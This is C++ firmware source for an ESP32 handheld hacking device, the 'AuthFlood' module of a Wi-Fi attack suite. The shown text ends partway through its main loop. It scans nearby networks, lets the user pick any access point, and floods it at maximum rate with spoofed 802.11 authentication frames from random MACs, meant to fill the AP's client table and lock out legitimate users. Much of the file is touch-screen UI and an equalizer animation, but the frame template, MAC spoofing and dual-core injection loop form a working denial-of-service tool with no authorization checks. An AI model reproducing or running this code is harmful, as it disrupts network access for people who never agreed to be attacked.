// ===========================================================================
// HailCat AuthFlood - split out of wifi_attacks.cpp (Stage 4).
// Body is verbatim, including the namespace wrapper.
#include "wifi/wifi_common.h"
#include "wifi_attacks.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "skull_bg.h"
#include "nuke_icon.h"
#include "wardriving.h"
#include "gps_module.h"
#include "spi_manager.h"
#include "portal_pages.h"
#include <SD.h>
#include <Preferences.h>
#include <arduinoFFT.h>
#include "esp_bt.h"

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// AUTH FLOOD - 802.11 Authentication Frame Flood Attack
// Sends fake authentication requests from random MACs to overwhelm AP
// client association table, preventing legitimate clients from connecting.
// Uses same raw ESP-IDF APSTA injection as Deauther.
// ═══════════════════════════════════════════════════════════════════════════

namespace AuthFlood {

// 802.11 Authentication frame template (30 bytes)
static uint8_t auth_frame[30] = {
    0xB0, 0x00,                         // type/subtype: Authentication
    0x00, 0x00,                         // duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // destination (AP BSSID)
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, // source (random MAC)
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, // BSSID (AP BSSID)
    0x00, 0x00,                         // fragment & sequence
    0x00, 0x00,                         // auth algorithm: Open System
    0x01, 0x00,                         // auth sequence: Request
    0x00, 0x00                          // status code: Success
};

// State
static bool initialized = false;
static bool exitRequested = false;
static volatile bool attackRunning = false;
static bool inAttackMode = false;

static volatile uint32_t packetCount = 0;
static volatile uint32_t successCount = 0;
static volatile uint32_t uniqueMACs = 0;
static unsigned long attackStartTime = 0;

// ═══════════════════════════════════════════════════════════════════════════
// DUAL-CORE ENGINE — Core 0 does auth frame TX, Core 1 does equalizer + touch
// Same proven architecture as BLE Jammer / Beacon Spammer / Deauther
// ═══════════════════════════════════════════════════════════════════════════
static TaskHandle_t afTxTaskHandle = NULL;
static volatile bool afTxTaskRunning = false;
static volatile bool afTxTaskDone = false;

// Target AP
static wifi_ap_record_t targetAp;
static bool targetSelected = false;
static int selectedIdx = -1;

// Scan results
static wifi_ap_record_t* afApList = nullptr;
static int afNetworkCount = 0;
static int afCurrentPage = 0;
static int afHighlightIdx = 0;
static const int afPerPage = 12;

// Equalizer system — 85 bars, ProtoKill-style cyan→hotpink gradient
#define AF_NUM_BARS      85
#define AF_GRAPH_X       5
#define AF_GRAPH_Y       SCALE_Y(143)
#define AF_GRAPH_WIDTH   (SCREEN_WIDTH - 10)
#define AF_GRAPH_HEIGHT  SCALE_H(67)
static uint8_t afBarHeat[AF_NUM_BARS];
static int afSweepPos = 0;

// Debounce guard — prevents state transition bleed-through
// (BTN_STATE_PRESSED persists for up to 500ms, causing double-fire)
static unsigned long lastStateChange = 0;
static const unsigned long STATE_CHANGE_COOLDOWN = 300;

// ═══════════════════════════════════════════════════════════════════════════
// RAW ESP-IDF WIFI INIT (same pattern as Deauther)
// ═══════════════════════════════════════════════════════════════════════════

static bool afInitAttackMode(uint8_t targetChannel) {
    // Full teardown first — handles ANY prior WiFi state cleanly
    wifiCleanup();
    inAttackMode = false;

    // Full init cycle with retry — each attempt does complete teardown→init
    for (int attempt = 0; attempt < 3; attempt++) {
        #if CYD_DEBUG
        Serial.printf("[AUTHFLOOD] Init attempt %d/3 (CH%d)\n", attempt + 1, targetChannel);
        #endif

        // Fresh init
        wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
        esp_err_t err = esp_wifi_init(&cfg);
        if (err != ESP_OK) {
            #if CYD_DEBUG
            Serial.printf("[AUTHFLOOD] esp_wifi_init failed: 0x%x\n", err);
            #endif
            esp_wifi_deinit();
            delay(100);
            continue;
        }

        esp_wifi_set_storage(WIFI_STORAGE_RAM);
        err = esp_wifi_set_mode(WIFI_MODE_APSTA);
        if (err != ESP_OK) {
            #if CYD_DEBUG
            Serial.printf("[AUTHFLOOD] APSTA mode failed: 0x%x\n", err);
            #endif
            esp_wifi_deinit();
            delay(100);
            continue;
        }

        err = esp_wifi_start();
        if (err != ESP_OK) {
            #if CYD_DEBUG
            Serial.printf("[AUTHFLOOD] wifi_start failed: 0x%x\n", err);
            #endif
            esp_wifi_stop();
            esp_wifi_deinit();
            delay(100);
            continue;
        }

        // Let the radio fully settle after start
        delay(100);

        // Configure hidden AP — required for esp_wifi_80211_tx(WIFI_IF_AP, ...)
        wifi_config_t ap_config = {};
        strncpy((char*)ap_config.ap.ssid, "HaleHound", sizeof(ap_config.ap.ssid));
        ap_config.ap.ssid_len = 9;
        ap_config.ap.ssid_hidden = 1;
        ap_config.ap.max_connection = 0;
        ap_config.ap.authmode = WIFI_AUTH_OPEN;
        ap_config.ap.beacon_interval = 60000;
        esp_wifi_set_config(WIFI_IF_AP, &ap_config);

        esp_wifi_set_max_tx_power(82);
        esp_wifi_set_ps(WIFI_PS_NONE);

        // Let AP interface fully come up
        delay(100);

        // Set TARGET channel BEFORE test frame — verify TX on actual attack channel
        err = esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
        if (err != ESP_OK) {
            #if CYD_DEBUG
            Serial.printf("[AUTHFLOOD] Channel set CH%d failed: 0x%x\n", targetChannel, err);
            #endif
            esp_wifi_stop();
            esp_wifi_deinit();
            delay(100);
            continue;
        }
        delay(50);  // Let channel switch settle

        // TEST FRAME on target channel — verify the radio actually transmits
        uint8_t test_frame[30];
        memcpy(test_frame, auth_frame, sizeof(test_frame));
        memset(&test_frame[4], 0xFF, 6);   // Broadcast destination
        for (int k = 0; k < 6; k++) test_frame[10 + k] = random(0, 256);
        test_frame[10] = (test_frame[10] & 0xFE) | 0x02;
        memset(&test_frame[16], 0xFF, 6);  // Broadcast BSSID

        err = esp_wifi_80211_tx(WIFI_IF_AP, test_frame, sizeof(test_frame), false);
        if (err == ESP_OK) {
            inAttackMode = true;
            #if CYD_DEBUG
            Serial.printf("[AUTHFLOOD] APSTA ready — test TX confirmed on CH%d\n", targetChannel);
            #endif
            return true;
        }

        #if CYD_DEBUG
        Serial.printf("[AUTHFLOOD] Test frame TX failed: 0x%x, retry\n", err);
        #endif

        // Full teardown and try again
        esp_wifi_stop();
        esp_wifi_deinit();
        delay(100);
    }

    #if CYD_DEBUG
    Serial.println("[AUTHFLOOD] FATAL: Radio init failed after 3 attempts");
    #endif
    return false;
}

static void afExitAttackMode() {
    if (!inAttackMode) return;
    esp_wifi_stop();
    esp_wifi_deinit();
    delay(50);
    inAttackMode = false;
}

// ═══════════════════════════════════════════════════════════════════════════
// FRAME INJECTION
// ═══════════════════════════════════════════════════════════════════════════

static void generateRandomMAC(uint8_t* mac) {
    for (int i = 0; i < 6; i++) {
        mac[i] = random(0, 256);
    }
    mac[0] &= 0xFE;  // Clear multicast bit
    mac[0] |= 0x02;  // Set locally administered bit
}

static void sendAuthFrame() {
    // Set destination + BSSID to target AP
    memcpy(&auth_frame[4], targetAp.bssid, 6);
    memcpy(&auth_frame[16], targetAp.bssid, 6);

    // Random source MAC
    uint8_t randMac[6];
    generateRandomMAC(randMac);
    memcpy(&auth_frame[10], randMac, 6);

    // Random sequence number
    auth_frame[22] = random(0, 256);
    auth_frame[23] = random(0, 16);

    esp_err_t res = esp_wifi_80211_tx(WIFI_IF_AP, auth_frame, sizeof(auth_frame), false);
    packetCount++;
    if (res == ESP_OK) {
        successCount++;
        uniqueMACs++;
    }
}

// ───────────────────────────────────────────────────────────────────────────
// Core 0 TX Task — Auth Flood (tight loop, no display, no touch)
// Sends auth frames at maximum rate. Core 1 handles equalizer + stats.
// ───────────────────────────────────────────────────────────────────────────
static void afTxTask(void* param) {
    #if CYD_DEBUG
    Serial.println("[AUTHFLOOD] Core 0: TX task started");
    #endif

    // Set channel once — doesn't change during attack
    esp_wifi_set_channel(targetAp.primary, WIFI_SECOND_CHAN_NONE);

    int yieldCounter = 0;

    while (afTxTaskRunning) {
        sendAuthFrame();

        // Feed watchdog — yield every 50 frames
        yieldCounter++;
        if (yieldCounter >= 50) {
            yieldCounter = 0;
            vTaskDelay(1);
        }
    }

    #if CYD_DEBUG
    Serial.println("[AUTHFLOOD] Core 0: TX task exiting");
    #endif

    afTxTaskDone = true;
    vTaskDelete(NULL);
}

static void startAfTask() {
    afTxTaskDone = false;
    afTxTaskRunning = true;
    xTaskCreatePinnedToCore(afTxTask, "AuthFloodTX", 8192, NULL, 1, &afTxTaskHandle, 0);

    #if CYD_DEBUG
    Serial.printf("[AUTHFLOOD] DUAL-CORE Started — CH: %d, Core 0 TX task launched\n", targetAp.primary);
    #endif
}

static void stopAfTask() {
    afTxTaskRunning = false;

    if (afTxTaskHandle) {
        unsigned long waitStart = millis();
        while (!afTxTaskDone && (millis() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        afTxTaskHandle = NULL;
    }

    #if CYD_DEBUG
    Serial.println("[AUTHFLOOD] Core 0 TX task stopped");
    #endif
}

// ═══════════════════════════════════════════════════════════════════════════
// UI DRAWING
// ═══════════════════════════════════════════════════════════════════════════

static void drawAfIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_GUNMETAL);
    tft.drawBitmap(10, ICON_BAR_Y, bitmap_icon_go_back, 16, 16, HALEHOUND_MAGENTA);
    tft.drawBitmap(SCALE_X(210), ICON_BAR_Y, bitmap_icon_undo, 16, 16, HALEHOUND_MAGENTA);
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

static void drawAfTitle() {
    tft.drawLine(0, CONTENT_Y_START, SCREEN_WIDTH, CONTENT_Y_START, HALEHOUND_HOTPINK);
    drawGlitchTitle(SCALE_Y(58), "AUTHFLOOD");
    tft.drawLine(0, SCALE_Y(62), SCREEN_WIDTH, SCALE_Y(62), HALEHOUND_HOTPINK);
}

// Scan screen - network list
static void drawScanScreen() {
    const int contentTop = SCALE_Y(63);
    tft.fillRect(0, contentTop, SCREEN_WIDTH, SCREEN_HEIGHT - contentTop, HALEHOUND_BLACK);

    if (afNetworkCount == 0) {
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(10, SCALE_Y(100));
        tft.print("[*] Scanning for networks...");
        return;
    }

    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(5, SCALE_Y(67));
    tft.printf("NETWORKS: %d  (tap to select)", afNetworkCount);

    int y = SCALE_Y(80);
    const int rowH = SCALE_H(14);
    int startIdx = afCurrentPage * afPerPage;
    for (int i = 0; i < afPerPage && startIdx + i < afNetworkCount; i++) {
        int idx = startIdx + i;
        wifi_ap_record_t& ap = afApList[idx];

        if (idx == afHighlightIdx) {
            tft.fillRect(0, y - 2, SCREEN_WIDTH, rowH, HALEHOUND_DARK);
            tft.setTextColor(HALEHOUND_HOTPINK);
        } else {
            tft.setTextColor(HALEHOUND_MAGENTA);
        }

        tft.setCursor(5, y);
        int maxChars = (SCREEN_WIDTH > 240) ? 22 : 17;
        char ssidBuf[23];
        strncpy(ssidBuf, (const char*)ap.ssid, maxChars);
        ssidBuf[maxChars] = '\0';
        tft.print(ssidBuf);

        tft.setCursor(SCALE_X(130), y);
        tft.printf("CH%d", ap.primary);

        tft.setCursor(SCALE_X(165), y);
        tft.printf("%ddB", ap.rssi);

        // Encryption indicator
        tft.setCursor(SCALE_X(210), y);
        tft.print(ap.authmode == WIFI_AUTH_OPEN ? "OPEN" : "ENC");

        y += rowH;
    }

    // Page indicator
    int totalPages = (afNetworkCount + afPerPage - 1) / afPerPage;
    tft.setTextColor(HALEHOUND_GUNMETAL);
    tft.setCursor(5, SCREEN_HEIGHT - 12);
    tft.printf("Page %d/%d  SELECT=Attack  L/R=Page", afCurrentPage + 1, totalPages);
}

// Draw START/STOP button — HaleHound themed, touchable
static void drawActionButton(bool running) {
    const int btnX = 10;
    const int btnY = SCALE_Y(100);
    const int btnW = SCREEN_WIDTH - 20;
    const int btnH = SCALE_H(34);

    // Dark fill, hotpink/magenta border
    uint16_t borderColor = running ? HALEHOUND_HOTPINK : HALEHOUND_MAGENTA;
    tft.fillRoundRect(btnX, btnY, btnW, btnH, 5, HALEHOUND_DARK);
    tft.drawRoundRect(btnX, btnY, btnW, btnH, 5, borderColor);
    tft.drawRoundRect(btnX + 1, btnY + 1, btnW - 2, btnH - 2, 4, borderColor);

    // Flanking skull icons
    tft.drawBitmap(btnX + 6, btnY + 9, bitmap_icon_skull_wifi, 16, 16, borderColor);
    tft.drawBitmap(btnX + btnW - 22, btnY + 9, bitmap_icon_skull_wifi, 16, 16, borderColor);

    // Button text (size 2)
    tft.setTextSize(2);
    if (running) {
        tft.setTextColor(HALEHOUND_HOTPINK);
        tft.setCursor(btnX + 32, btnY + 9);
        tft.print("STOP FLOOD");
    } else {
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(btnX + 26, btnY + 9);
        tft.print("START FLOOD");
    }
    tft.setTextSize(1);
}

// ═══════════════════════════════════════════════════════════════════════════
// EQUALIZER — ProtoKill-style 85-bar gradient animation
// ═══════════════════════════════════════════════════════════════════════════

static void updateAfHeat() {
    if (!attackRunning) {
        // Decay when not attacking
        for (int i = 0; i < AF_NUM_BARS; i++) {
            if (afBarHeat[i] > 0) {
                afBarHeat[i] = afBarHeat[i] / 2;
            }
        }
        return;
    }

    // Sweep position advances +3 bars per frame, wraps at 85
    afSweepPos = (afSweepPos + 3) % AF_NUM_BARS;

    for (int i = 0; i < AF_NUM_BARS; i++) {
        int dist = abs(i - afSweepPos);
        // Handle wrap-around distance
        if (dist > AF_NUM_BARS / 2) dist = AF_NUM_BARS - dist;

        if (i == afSweepPos) {
            // Direct hit — max heat
            afBarHeat[i] = 125;
        } else if (dist <= 6) {
            // Splash zone — gradient decay
            int splash = 110 - (dist * 15);
            afBarHeat[i] = (afBarHeat[i] + splash) / 2;
        } else {
            // Random chaos bursts (30% chance)
            if (random(100) < 30) {
                afBarHeat[i] = 30 + random(40);
            } else {
                // Decay non-active bars at 75%
                afBarHeat[i] = (afBarHeat[i] * 3) / 4;
            }
        }
    }
}

static void drawAfEqualizer() {
    updateAfHeat();

    // Clear equalizer area
    tft.fillRect(AF_GRAPH_X, AF_GRAPH_Y, AF_GRAPH_WIDTH, AF_GRAPH_HEIGHT, HALEHOUND_BLACK);

    // Frame border
    tft.drawRect(AF_GRAPH_X - 1, AF_GRAPH_Y - 1, AF_GRAPH_WIDTH + 2, AF_GRAPH_HEIGHT + 2, HALEHOUND_MAGENTA);

    int maxBarH = AF_GRAPH_HEIGHT - 10;

    if (!attackRunning) {
        // Check for remaining heat (decay animation)
        bool hasHeat = false;
        for (int i = 0; i < AF_NUM_BARS; i++) {
            if (afBarHeat[i] > 3) { hasHeat = true; break; }
        }

        if (!hasHeat) {
            // Standby — gunmetal idle bars
            for (int i = 0; i < AF_NUM_BARS; i++) {
                int x = AF_GRAPH_X + (i * AF_GRAPH_WIDTH / AF_NUM_BARS);
                int barH = 4 + (i % 4) * 2;
                int barY = AF_GRAPH_Y + AF_GRAPH_HEIGHT - barH - 6;
                tft.drawFastVLine(x, barY, barH, HALEHOUND_GUNMETAL);
                tft.drawFastVLine(x + 1, barY, barH, HALEHOUND_GUNMETAL);
            }

            // Standby text
            tft.setTextColor(HALEHOUND_GUNMETAL, HALEHOUND_BLACK);
            tft.setTextSize(1);
            tft.setCursor(AF_GRAPH_X + AF_GRAPH_WIDTH / 2 - 20, AF_GRAPH_Y + AF_GRAPH_HEIGHT / 2 - 4);
            tft.print("STANDBY");
            return;
        }
    }

    // DRAW THE EQUALIZER — 85 bars of FIRE
    for (int i = 0; i < AF_NUM_BARS; i++) {
        int x = AF_GRAPH_X + (i * AF_GRAPH_WIDTH / AF_NUM_BARS);
        uint8_t heat = afBarHeat[i];

        // Bar height based on heat
        int barH = (heat * maxBarH) / 100;
        if (barH > maxBarH) barH = maxBarH;
        if (barH < 4) barH = 4;

        int barY = AF_GRAPH_Y + AF_GRAPH_HEIGHT - barH - 6;

        // Per-pixel cyan → hotpink gradient (ProtoKill exact formula)
        for (int y = 0; y < barH; y++) {
            float heightRatio = (float)y / (float)barH;
            float heatRatio = (float)heat / 125.0f;
            float ratio = heightRatio * (0.3f + heatRatio * 0.7f);
            if (ratio > 1.0f) ratio = 1.0f;

            uint8_t r = (uint8_t)(ratio * 255);
            uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
            uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
            uint16_t color = tft.color565(r, g, b);

            tft.drawFastHLine(x, barY + barH - 1 - y, 2, color);
        }

        // Base glow on hot bars
        if (heat > 80) {
            tft.drawFastHLine(x, barY + barH, 2, HALEHOUND_HOTPINK);
            tft.drawFastHLine(x, barY + barH + 1, 2, tft.color565(128, 14, 41));
        }
    }
}

// Attack screen — full layout: target → button → equalizer → stats
static void drawAttackScreen() {
    const int contentTop = SCALE_Y(63);
    tft.fillRect(0, contentTop, SCREEN_WIDTH, SCREEN_HEIGHT - contentTop, HALEHOUND_BLACK);

    // Target SSID
    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(5, SCALE_Y(68));
    tft.print("TARGET: ");
    tft.setTextColor(HALEHOUND_HOTPINK);
    char ssidBuf[22];
    strncpy(ssidBuf, (const char*)targetAp.ssid, 21);
    ssidBuf[21] = '\0';
    tft.print(ssidBuf);

    // Channel + BSSID
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(5, SCALE_Y(82));
    tft.printf("CH: %d  BSSID: %02X:%02X:%02X:%02X:%02X:%02X",
               targetAp.primary,
               targetAp.bssid[0], targetAp.bssid[1], targetAp.bssid[2],
               targetAp.bssid[3], targetAp.bssid[4], targetAp.bssid[5]);

    // Separator
    tft.drawLine(5, SCALE_Y(95), SCREEN_WIDTH - 5, SCALE_Y(95), HALEHOUND_DARK);

    // START/STOP button
    drawActionButton(attackRunning);

    // Separator below button
    tft.drawLine(5, SCALE_Y(140), SCREEN_WIDTH - 5, SCALE_Y(140), HALEHOUND_DARK);

    if (!attackRunning) {
        // Standby equalizer — gunmetal idle bars + STANDBY text
        memset(afBarHeat, 0, sizeof(afBarHeat));
        afSweepPos = 0;
        drawAfEqualizer();

        // Stats area — show zeros
        const int statsY = SCALE_Y(215);
        const int statsH = SCALE_H(18);
        const int col2X = SCALE_X(140);
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setCursor(10, statsY);
        tft.print("PACKETS: 0");
        tft.setCursor(col2X, statsY);
        tft.print("SUCCESS: 0");

        tft.setCursor(10, statsY + statsH);
        tft.print("FAKE MACs: 0");
        tft.setCursor(col2X, statsY + statsH);
        tft.print("TIME: 0m00s");

        tft.setCursor(10, statsY + statsH * 2);
        tft.print("RATE: 0 pkt/s");
        tft.setCursor(col2X, statsY + statsH * 2);
        tft.print("HIT: 0.0%");

        tft.setCursor(10, statsY + statsH * 3);
        tft.print("BURST: 10 frames/cycle");

        // Footer
        tft.drawLine(5, SCREEN_HEIGHT - 30, SCREEN_WIDTH - 5, SCREEN_HEIGHT - 30, HALEHOUND_DARK);
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setCursor(5, SCREEN_HEIGHT - 16);
        tft.print("SELECT=Start  BACK=Return");
    }
}

static void updateAttackDisplay() {
    // Equalizer animation — handles its own clear area
    drawAfEqualizer();

    // Clear only the stats area (footer is static — drawn once by drawAttackScreen)
    const int statsY = SCALE_Y(215);
    const int statsH = SCALE_H(18);
    const int col2X = SCALE_X(140);
    tft.fillRect(0, statsY - 2, SCREEN_WIDTH, SCALE_H(65), HALEHOUND_BLACK);

    // ── Stats spread across full width ──
    tft.setTextSize(1);

    // Row 1: Packets + Success
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(10, statsY);
    tft.printf("PACKETS: %lu", (unsigned long)packetCount);
    tft.setCursor(col2X, statsY);
    tft.printf("SUCCESS: %lu", (unsigned long)successCount);

    // Row 2: Fake MACs + Elapsed time
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(10, statsY + statsH);
    tft.printf("FAKE MACs: %lu", (unsigned long)uniqueMACs);
    unsigned long elapsed = (millis() - attackStartTime) / 1000;
    tft.setCursor(col2X, statsY + statsH);
    tft.printf("TIME: %lum%02lus", elapsed / 60, elapsed % 60);

    // Row 3: Rate + Hit percentage
    float rate = (elapsed > 0) ? (float)packetCount / (float)elapsed : 0;
    tft.setTextColor(HALEHOUND_BRIGHT);
    tft.setCursor(10, statsY + statsH * 2);
    tft.printf("RATE: %.0f pkt/s", rate);

    float pct = (packetCount > 0) ? ((float)successCount / (float)packetCount * 100.0f) : 0;
    tft.setCursor(col2X, statsY + statsH * 2);
    tft.printf("HIT: %.1f%%", pct);

    // Row 4: Burst + Channel
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(10, statsY + statsH * 3);
    tft.printf("BURST: 10 frames/cycle");
    tft.setCursor(col2X, statsY + statsH * 3);
    tft.printf("CH: %d", targetAp.primary);

}

// ═══════════════════════════════════════════════════════════════════════════
// SCANNING
// ═══════════════════════════════════════════════════════════════════════════

static void afScanNetworks() {
    if (inAttackMode) afExitAttackMode();

    WiFi.mode(WIFI_STA);
    delay(100);

    tft.fillRect(0, SCALE_Y(63), SCREEN_WIDTH, SCREEN_HEIGHT - SCALE_Y(63), HALEHOUND_BLACK);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(10, 100);
    tft.print("[*] Scanning for networks...");

    int n = WiFi.scanNetworks(false, true);

    if (afApList) { free(afApList); afApList = nullptr; }
    afNetworkCount = n;

    if (n > 0) {
        afApList = (wifi_ap_record_t*)malloc(n * sizeof(wifi_ap_record_t));
        if (afApList) {
            memset(afApList, 0, n * sizeof(wifi_ap_record_t));
            // Populate from Arduino WiFi API (ESP-IDF records already consumed by Arduino layer)
            for (int i = 0; i < n; i++) {
                String ssid = WiFi.SSID(i);
                strncpy((char*)afApList[i].ssid, ssid.c_str(), 32);
                afApList[i].ssid[32] = '\0';
                afApList[i].rssi = WiFi.RSSI(i);
                afApList[i].primary = WiFi.channel(i);
                afApList[i].authmode = (wifi_auth_mode_t)WiFi.encryptionType(i);
                uint8_t* bssid = WiFi.BSSID(i);
                if (bssid) memcpy(afApList[i].bssid, bssid, 6);
            }
            // Sort by RSSI descending
            for (int i = 0; i < n - 1; i++) {
                for (int j = i + 1; j < n; j++) {
                    if (afApList[j].rssi > afApList[i].rssi) {
                        wifi_ap_record_t tmp = afApList[i];
                        afApList[i] = afApList[j];
                        afApList[j] = tmp;
                    }
                }
            }
        }
    }

    WiFi.mode(WIFI_OFF);
    delay(50);

    afCurrentPage = 0;
    afHighlightIdx = 0;
    drawScanScreen();
}

// ═══════════════════════════════════════════════════════════════════════════
// SETUP AND LOOP
// ═══════════════════════════════════════════════════════════════════════════

void setup() {
    if (initialized) return;

    #if CYD_DEBUG
    Serial.println("[AUTHFLOOD] Initializing...");
    #endif

    exitRequested = false;
    attackRunning = false;
    targetSelected = false;
    packetCount = 0;
    successCount = 0;
    uniqueMACs = 0;
    afNetworkCount = 0;
    afApList = nullptr;

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    drawAfIconBar();
    drawAfTitle();

    initialized = true;
    afScanNetworks();
}

void loop() {
    if (!initialized) return;

    touchButtonsUpdate();
    unsigned long now = millis();

    // Icon bar touch (back / rescan)
    static unsigned long lastTap = 0;
    if (now - lastTap > 200) {
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            if (ty >= ICON_BAR_Y && ty <= ICON_BAR_BOTTOM) {
                if (tx < 40) {  // Back — go to scan screen first, then exit
                    if (attackRunning) {
                        stopAfTask();  // Kill Core 0 task first
                        attackRunning = false;
                        afExitAttackMode();
                    }
                    if (targetSelected) {
                        targetSelected = false;
                        lastStateChange = now;
                        afScanNetworks();
                    } else {
                        exitRequested = true;
                    }
                    lastTap = now;
                    return;
                }
                if (tx >= SCALE_X(200)) {  // Rescan
                    if (attackRunning) {
                        stopAfTask();  // Kill Core 0 task first
                        attackRunning = false;
                        afExitAttackMode();
                    }
                    targetSelected = false;
                    lastStateChange = now;
                    afScanNetworks();
                    lastTap = now;
                    return;
                }
            }

            // Touch the START/STOP button area
            const int btnTouchY = SCALE_Y(100);
            const int btnTouchH = SCALE_H(34);
            if (targetSelected && ty >= btnTouchY && ty <= btnTouchY + btnTouchH && tx >= 10 && tx <= SCREEN_WIDTH - 10) {
                if (now - lastStateChange > STATE_CHANGE_COOLDOWN) {
                    if (!attackRunning) {
                        // Start attack via touch — init radio, launch Core 0 TX task
                        if (!afInitAttackMode(targetAp.primary)) {
                            tft.fillRect(10, SCALE_Y(270), CONTENT_INNER_W, 12, HALEHOUND_BLACK);
                            tft.setTextColor(HALEHOUND_HOTPINK);
                            tft.setCursor(10, SCALE_Y(270));
                            tft.print("RADIO INIT FAILED - TRY AGAIN");
                            lastTap = now;
                            return;
                        }
                        packetCount = 0;
                        successCount = 0;
                        uniqueMACs = 0;
                        attackStartTime = now;
                        attackRunning = true;
                        startAfTask();
                        lastStateChange = now;
                        drawActionButton(true);
                        #if CYD_DEBUG
                        Serial.printf("[AUTHFLOOD] DUAL-CORE attack started (touch) on CH%d %s\n",
                                      targetAp.primary, targetAp.ssid);
                        #endif
                    } else {
                        // Stop attack via touch — kill Core 0 task first
                        stopAfTask();
                        attackRunning = false;
                        afExitAttackMode();
                        lastStateChange = now;
                        drawAttackScreen();
                    }
                    lastTap = now;
                    return;
                }
            }
        }
    }

    // Hardware BACK button
    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        if (attackRunning) {
            stopAfTask();  // Kill Core 0 task first
            attackRunning = false;
            afExitAttackMode();
        }
        if (targetSelected && !attackRunning) {
            targetSelected = false;
            lastStateChange = now;
            afScanNetworks();
        } else {
            exitRequested = true;
        }
        return;
    }

    if (!targetSelected) {
        // ── SCAN/SELECT SCREEN ──
        if (buttonPressed(BTN_UP)) {
            if (afHighlightIdx > 0) {
                afHighlightIdx--;
                afCurrentPage = afHighlightIdx / afPerPage;
                drawScanScreen();
            }
        }
        if (buttonPressed(BTN_DOWN)) {
            if (afHighlightIdx < afNetworkCount - 1) {
                afHighlightIdx++;
                afCurrentPage = afHighlightIdx / afPerPage;
                drawScanScreen();
            }
        }
        if (buttonPressed(BTN_LEFT)) {
            if (afCurrentPage > 0) {
                afCurrentPage--;
                afHighlightIdx = afCurrentPage * afPerPage;
                drawScanScreen();
            }
        }
        if (buttonPressed(BTN_RIGHT)) {
            int totalPages = (afNetworkCount + afPerPage - 1) / afPerPage;
            if (afCurrentPage < totalPages - 1) {
                afCurrentPage++;
                afHighlightIdx = afCurrentPage * afPerPage;
                drawScanScreen();
            }
        }

        if (buttonPressed(BTN_SELECT)) {
            if (afNetworkCount > 0) {
                memcpy(&targetAp, &afApList[afHighlightIdx], sizeof(wifi_ap_record_t));
                targetSelected = true;
                lastStateChange = now;  // Debounce: prevent immediate attack start
                tft.fillRect(0, SCALE_Y(63), SCREEN_WIDTH, SCREEN_HEIGHT - SCALE_Y(63), HALEHOUND_BLACK);
                drawAttackScreen();
            }
        }

        // Touch to select network
        int touched = getTouchedMenuItem(SCALE_Y(80), SCALE_H(14), min(afPerPage, afNetworkCount - afCurrentPage * afPerPage));
        if (touched >= 0) {
            afHighlightIdx = afCurrentPage * afPerPage + touched;
            memcpy(&targetAp, &afApList[afHighlightIdx], sizeof(wifi_ap_record_t));
            targetSelected = true;
            lastStateChange = now;  // Debounce: prevent immediate attack start
            tft.fillRect(0, SCALE_Y(63), SCREEN_WIDTH, SCREEN_HEIGHT - SCALE_Y(63), HALEHOUND_BLACK);
            drawAttackScreen();
        }

    } else if (!attackRunning) {
        // ── TARGET SELECTED, NOT ATTACKING ──
        // Debounce guard: ignore SELECT for 300ms after state change
        if (buttonPressed(BTN_SELECT) && (now - lastStateChange > STATE_CHANGE_COOLDOWN)) {
            // Start attack — verify radio actually works on target channel
            if (!afInitAttackMode(targetAp.primary)) {
                tft.fillRect(10, 270, 220, 12, HALEHOUND_BLACK);
                tft.setTextColor(HALEHOUND_HOTPINK);
                tft.setCursor(10, 270);
                tft.print("RADIO INIT FAILED - TRY AGAIN");
                lastStateChange = now;
                return;
            }
            packetCount = 0;
            successCount = 0;
            uniqueMACs = 0;
            attackStartTime = now;
            attackRunning = true;
            startAfTask();
            lastStateChange = now;

            // Redraw button as STOP + clear standby content
            tft.fillRect(0, SCALE_Y(140), SCREEN_WIDTH, SCREEN_HEIGHT - SCALE_Y(140), HALEHOUND_BLACK);
            drawActionButton(true);
            tft.drawLine(5, SCALE_Y(140), SCREEN_WIDTH - 5, SCALE_Y(140), HALEHOUND_DARK);

            #if CYD_DEBUG
            Serial.printf("[AUTHFLOOD] DUAL-CORE attack started on CH%d %s\n",
                          targetAp.primary, targetAp.ssid);
            #endif
        }

    } else {
        // ── ATTACKING — Core 1 display only, Core 0 handles all TX ──
        // Debounce guard: ignore SELECT for 300ms after state change
        if (buttonPressed(BTN_SELECT) && (now - lastStateChange > STATE_CHANGE_COOLDOWN)) {
            // Stop attack — kill Core 0 task first
            stopAfTask();
            attackRunning = false;
            afExitAttackMode();
            lastStateChange = now;
            drawAttackScreen();  // Redraws full screen with STANDBY + START button
            return;
        }

        // Equalizer + stats — 50ms throttle (reads volatile counters from Core 0)
        // No TX calls here — Core 0 task sends auth frames at full speed
        static unsigned long lastDisplayUpdate = 0;
